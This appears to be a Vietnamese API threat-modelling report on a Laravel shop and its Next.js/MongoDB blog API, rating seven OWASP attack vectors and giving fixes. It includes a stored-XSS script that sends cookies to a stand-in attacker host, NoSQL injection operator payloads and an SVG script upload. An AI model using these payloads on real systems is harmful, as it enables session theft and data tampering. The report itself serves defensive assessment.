# Báo Cáo Đánh Giá Bảo Mật & Mô Hình Hóa Mối Đe Dọa (API Threat Modeling)
**Hệ thống:** KKM Website (Laravel) & KKM Blog API (Next.js & MongoDB)  
**Mục tiêu API:** `https://kkm-git-v10-nguyen-9917.vercel.app/`  
**Ngày thực hiện:** 03/11/2026  
**Chuẩn tham chiếu:** OWASP API Security Top 10 & OWASP Top 10 Web Vulnerabilities  

---

## 1. Tổng Quan Kiến Trúc & Luồng Dữ Liệu

Hệ thống hoạt động theo mô hình tích hợp lai (Hybrid Micro-service Architecture):
- **Client / Web Application:** Laravel (PHP 8.x, Blade Templates), phục vụ website thương mại điện tử KKM, xử lý giao diện bài viết qua `BlogService.php`.
- **API Service:** Next.js (App Router / API Routes) triển khai trên nền tảng Serverless của Vercel.
- **Database:** MongoDB (MongoDB Atlas) lưu trữ collections bài viết (`Post`) và hình ảnh (`BlogImage`).

```mermaid
flowchart LR
    User[Người dùng / Attacker] -->|Duyệt web / Xem blog| Laravel[Laravel Web Application]
    User -.->|Tấn công trực tiếp API| VercelAPI[Next.js API - Vercel Serverless]
    Laravel -->|HTTP GET/POST/PUT/DELETE| VercelAPI
    VercelAPI -->|Mongoose / Driver| Mongo[(MongoDB Atlas)]
    Laravel -->|Lưu bài viết 60s| Cache[(Local / Redis Cache)]
```

---

## 2. Danh Sách & Phân Tích Các Vector Tấn Công Khả Dĩ

### Vector 1: Broken Object Level Authorization (BOLA) & Thiếu Xác Thực Tầng API
- **Phân loại OWASP:** API1:2023 - Broken Object Level Authorization & API2:2023 - Broken Authentication
- **Mức độ rủi ro:** 🔴 **Nghiêm trọng (Critical)**
- **Hiện trạng:**
  Trong file `BlogService.php`:
  ```php
  // Gửi trực tiếp mà không có Authorization Header / Bearer Token
  Http::timeout(5)->post($this->getApiBaseUrl() . '/posts', $data);
  Http::timeout(5)->put($this->getApiBaseUrl() . '/posts/' . urlencode((string) $id), $data);
  Http::timeout(5)->delete($this->getApiBaseUrl() . '/posts/' . urlencode((string) $id));
  ```
- **Kịch bản khai thác:**
  - Endpoint API bị lộ thông qua URL hình ảnh `src="https://kkm-git-v10-nguyen-9917.vercel.app/api/images/..."` trên trang blog.
  - Bất kỳ ai không cần đăng nhập vẫn có thể gửi request `DELETE /api/posts/{id}` để xóa sạch cơ sở dữ liệu blog.
  - Kẻ tấn công có thể gửi `POST /api/posts` hoặc `PUT /api/posts/{id}` để sửa bài viết thành nội dung lừa đảo, chèn backlink SEO đen hoặc nội dung độc hại.

---

### Vector 2: Stored Cross-Site Scripting (XSS) qua API Payload & Blade Unescaped
- **Phân loại OWASP:** API3:2023 - Broken Object Property Level Authorization / A03:2021 - Injection
- **Mức độ rủi ro:** 🔴 **Nghiêm trọng (Critical)**
- **Hiện trạng:**
  - Tại giao diện hiển thị `show.blade.php`:
    ```blade
    <article class="blog-main-content">
        {!! $post->content !!}
    </article>
    ```
  - Cú pháp `{!! !!}` in mã thô mà không lọc HTML. API Next.js không có bước sanitize nội dung đầu vào trước khi lưu vào MongoDB.
- **Kịch bản khai thác:**
  - Kẻ tấn công chèn mã JavaScript độc hại vào trường `content` thông qua API:
    ```html
    <script>
      fetch('https://attacker.site/log?cookie=' + encodeURIComponent(document.cookie));
    </script>
    ```
  - Khi khách hàng hoặc Quản trị viên truy cập bài viết trên website Laravel, mã JavaScript sẽ tự động thực thi $\rightarrow$ Đánh cắp session cookie, token xác thực, hoặc giả mạo giao diện đăng nhập (phishing form).

---

### Vector 3: NoSQL Injection (MongoDB Injection)
- **Phân loại OWASP:** API3:2023 / A03:2021 - Injection
- **Mức độ rủi ro:** 🟠 **Cao (High)**
- **Hiện trạng:**
  Next.js API nhận tham số query từ URL như `?category=...` hoặc `?q=...` và truyền trực tiếp vào bộ lọc Mongoose/MongoDB:
  ```javascript
  // Ví dụ query dễ bị tổn thương
  const { category, q } = req.query;
  await Post.find({ category, title: { $regex: q } });
  ```
- **Kịch bản khai thác:**
  - Kẻ tấn công gửi các toán tử truy vấn dạng Object như `?category[$ne]=null` hoặc `?q[$regex]=.*`.
  - Trích xuất toàn bộ bài viết ở trạng thái ẩn (draft/unlisted), hoặc ép database thực hiện các phép so khớp regex tốn tài nguyên (ReDoS - Regular Expression Denial of Service).

---

### Vector 4: Lạm dụng Upload File & Làm Cạn Kiệt Bộ Nhớ (Storage DoS)
- **Phân loại OWASP:** API4:2023 - Unrestricted Resource Consumption
- **Mức độ rủi ro:** 🟠 **Cao (High)**
- **Hiện trạng:**
  Endpoint `POST /api/upload` cho phép tải lên file hoặc chuỗi Base64:
  ```json
  {
    "filename": "malicious.jpg",
    "contentType": "image/jpeg",
    "data": "data:image/jpeg;base64,..."
  }
  ```
  Dữ liệu này được lưu trực tiếp vào collection `BlogImage` trong MongoDB.
- **Kịch bản khai thác:**
  - **Storage Exhaustion (Denial of Wallet):** MongoDB Atlas (đặc biệt các gói M0 Free 512MB hoặc Shared Cluster) có giới hạn dung lượng lưu trữ cố định. Kẻ tấn công chạy script tự động bơm hàng ngàn payload Base64 dung lượng lớn vào collection $\rightarrow$ Gây tràn database, khiến toàn bộ ứng dụng sập hoặc chủ sở hữu bị tính phí quá hạn ngạch.
  - **SVG XSS / MIME Confusion:** Kẻ tấn công upload file `.svg` chứa script `<script>alert(1)</script>`. Khi truy cập `/api/images/{filename}`, nếu trình duyệt hiển thị dưới dạng XML/SVG, script sẽ thực thi trên chính domain của API.

---

### Vector 5: Tấn công Từ chối Dịch vụ (DoS) & Cạn kiệt Connection Pool
- **Phân loại OWASP:** API4:2023 - Unrestricted Resource Consumption
- **Mức độ rủi ro:** 🟡 **Trung bình (Medium)**
- **Hiện trạng:**
  API chạy trên Vercel Serverless Functions. Mỗi request có thể kích hoạt một instance serverless mới kết nối đến MongoDB.
- **Kịch bản khai thác:**
  - **Connection Pool Exhaustion:** Kẻ tấn công phát sinh lượng lớn request đồng thời. Vercel tự động scale hàng loạt container/lambda, mỗi container mở kết nối đến MongoDB Atlas $\rightarrow$ Vượt quá ngưỡng kết nối tối đa (`maxPoolSize` hoặc connection limit của gói MongoDB), khiến database từ chối kết nối từ ứng dụng chính.
  - **Serverless Invocations Drain:** Gửi liên tục hàng triệu request làm cạn kiệt số giờ thực thi Serverless Functions miễn phí trên tài khoản Vercel.

---

### Vector 6: Đầu Độc Bộ Nhớ Đệm Laravel (Cache Poisoning & Defacement)
- **Phân loại OWASP:** API8:2023 - Security Misconfiguration
- **Mức độ rủi ro:** 🟡 **Trung bình (Medium)**
- **Hiện trạng:**
  Laravel cấu hình bộ nhớ đệm 60 giây cho danh sách và chi tiết bài viết:
  ```php
  Cache::put($cacheKey, $arrayData, 60);
  ```
- **Kịch bản khai thác:**
  Kẻ tấn công sửa nội dung bài viết qua API. Laravel định kỳ fetch dữ liệu này và lưu vào Cache của Laravel. Toàn bộ người truy cập website thương mại điện tử KKM sẽ nhìn thấy nội dung giả mạo hoặc chứa quảng cáo độc hại trong suốt chu kỳ cache.

---

### Vector 7: Lỗi Cấu Hình CORS & Lộ Thông Tin Cấu Trúc Dữ Liệu
- **Phân loại OWASP:** API7:2023 - Server-Side Request Forgery / Security Misconfiguration
- **Mức độ rủi ro:** 🟢 **Thấp (Low)**
- **Hiện trạng:**
  API Next.js mở header `Access-Control-Allow-Origin: *` và trả về toàn bộ Document MongoDB gồm `_id`, `__v`, timestamp nội bộ, hoặc stack trace khi gặp lỗi xử lý.
- **Kịch bản khai thác:**
  - Dễ dàng scan, ánh xạ cấu trúc bảng và schema dữ liệu để chuẩn bị cho các đợt tấn công NoSQL Injection hoặc leo thang đặc quyền.

---

## 3. Ma Trận Đánh Giá Rủi Ro (Risk Matrix)

| STT | Vector Tấn Công | Khả Năng Xảy Ra | Tác Động Nghiệp Vụ | Mức Độ Rủi Ro Tổng Thể |
|:---:|:---|:---:|:---:|:---:|
| 1 | **BOLA & Unauthenticated CRUD** | Rất cao | Rất nghiêm trọng (Mất toàn bộ dữ liệu blog) | 🔴 **Critical** |
| 2 | **Stored XSS qua Blog Content** | Rất cao | Rất nghiêm trọng (Đánh cắp tài khoản Admin/User) | 🔴 **Critical** |
| 3 | **Storage Exhaustion qua Upload** | Cao | Cao (Sập database, phát sinh chi phí) | 🟠 **High** |
| 4 | **NoSQL Injection qua Query** | Trung bình | Cao (Rò rỉ dữ liệu, ReDoS) | 🟠 **High** |
| 5 | **Connection Pool Exhaustion DoS** | Cao | Trung bình (Gián đoạn dịch vụ tạm thời) | 🟡 **Medium** |
| 6 | **Cache Poisoning** | Cao | Trung bình (Thay đổi diện mạo trang web) | 🟡 **Medium** |
| 7 | **CORS & Information Disclosure** | Rất cao | Thấp (Thu thập thông tin trinh sát) | 🟢 **Low** |

---

## 4. Kế Hoạch Khắc Phục & Phòng Thủ Chi Tiết (Remediation Plan)

### Bước 1: Bảo vệ Endpoint API bằng Shared Secret (API Key)
1. Thêm biến môi trường trên Vercel:
   ```env
   BLOG_API_SECRET_KEY=kkm_secure_token_random_long_string_2026
   ```
2. Thêm middleware xác thực trên Next.js cho các phương thức `POST`, `PUT`, `DELETE`:
   ```typescript
   // Next.js middleware / API route check
   const apiKey = req.headers.get('x-api-key') || req.headers.get('authorization')?.replace('Bearer ', '');
   if (apiKey !== process.env.BLOG_API_SECRET_KEY) {
       return NextResponse.json({ error: 'Unauthorized' }, { status: 401 });
   }
   ```
3. Cập nhật `BlogService.php` trên Laravel để truyền API Key:
   ```php
   Http::withHeaders([
       'X-API-Key' => config('services.blog_api.key'),
   ])->post(...);
   ```

### Bước 2: Khử trùng nội dung HTML (HTML Sanitization)
- **Phía Laravel (`show.blade.php`):** Sử dụng thư viện `mews/purifier` hoặc `clean()`:
  ```blade
  {!! clean($post->content) !!}
  ```
- **Phía Next.js API:** Dùng `isomorphic-dompurify` làm sạch trường `content` trước khi ghi vào MongoDB.

### Bước 3: Kiểm soát Upload File & Tách Rời Khỏi Database
- Không lưu ảnh trực tiếp dưới dạng Base64 vào MongoDB. Sử dụng giải pháp lưu trữ object storage chuyên dụng như **Cloudinary**, **AWS S3** hoặc **Vercel Blob**.
- Giới hạn kích thước file tải lên (tối đa 2MB - 5MB) và kiểm tra Magic Bytes (chỉ chấp nhận `image/jpeg`, `image/png`, `image/webp`). Cấm hoàn toàn file `.svg`, `.html`, `.exe`.

### Bước 4: Chống NoSQL Injection & Giới Hạn Tần Suất (Rate Limiting)
- Ép kiểu dữ liệu nghiêm ngặt trong Next.js API (`String(req.query.q)`).
- Tránh dùng toán tử `$where` hoặc trực tiếp truyền Object từ request vào Mongoose filter.
- Cài đặt `@upstash/ratelimit` hoặc Cloudflare WAF phía trước domain Vercel để chống DDoS và quét tự động.

